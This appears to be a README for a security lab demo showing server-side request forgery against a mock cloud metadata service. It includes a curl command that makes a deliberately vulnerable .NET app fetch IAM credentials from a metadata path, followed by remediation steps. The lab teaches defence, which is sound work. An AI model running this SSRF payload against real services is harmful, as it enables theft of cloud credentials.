# Demo 13: SSRF to Cloud Metadata

## Objective
Exploit a Server-Side Request Forgery vulnerability to access the cloud instance metadata endpoint and steal temporary IAM credentials.

## Prerequisites
- .NET 9 SDK

## Run
```bash
# Terminal 1 — vulnerable app
cd vulnerable-app && dotnet run

# Terminal 2 — mock metadata endpoint
cd metadata-mock && dotnet run
```

## Attack
```bash
bash attack.sh
# or directly:
curl -s "http://localhost:5000/api/preview?url=http://localhost:8888/latest/meta-data/iam/security-credentials/my-role" | jq .
```

## Expected
The SSRF-vulnerable app fetches the mock metadata endpoint and returns fake AWS IAM credentials.

## Remediation
1. Enforce IMDSv2 on AWS (requires PUT with TTL token)
2. Validate and allowlist URLs — block private IPs and link-local addresses (169.254.x.x)
3. Use Workload Identity instead of instance metadata credentials
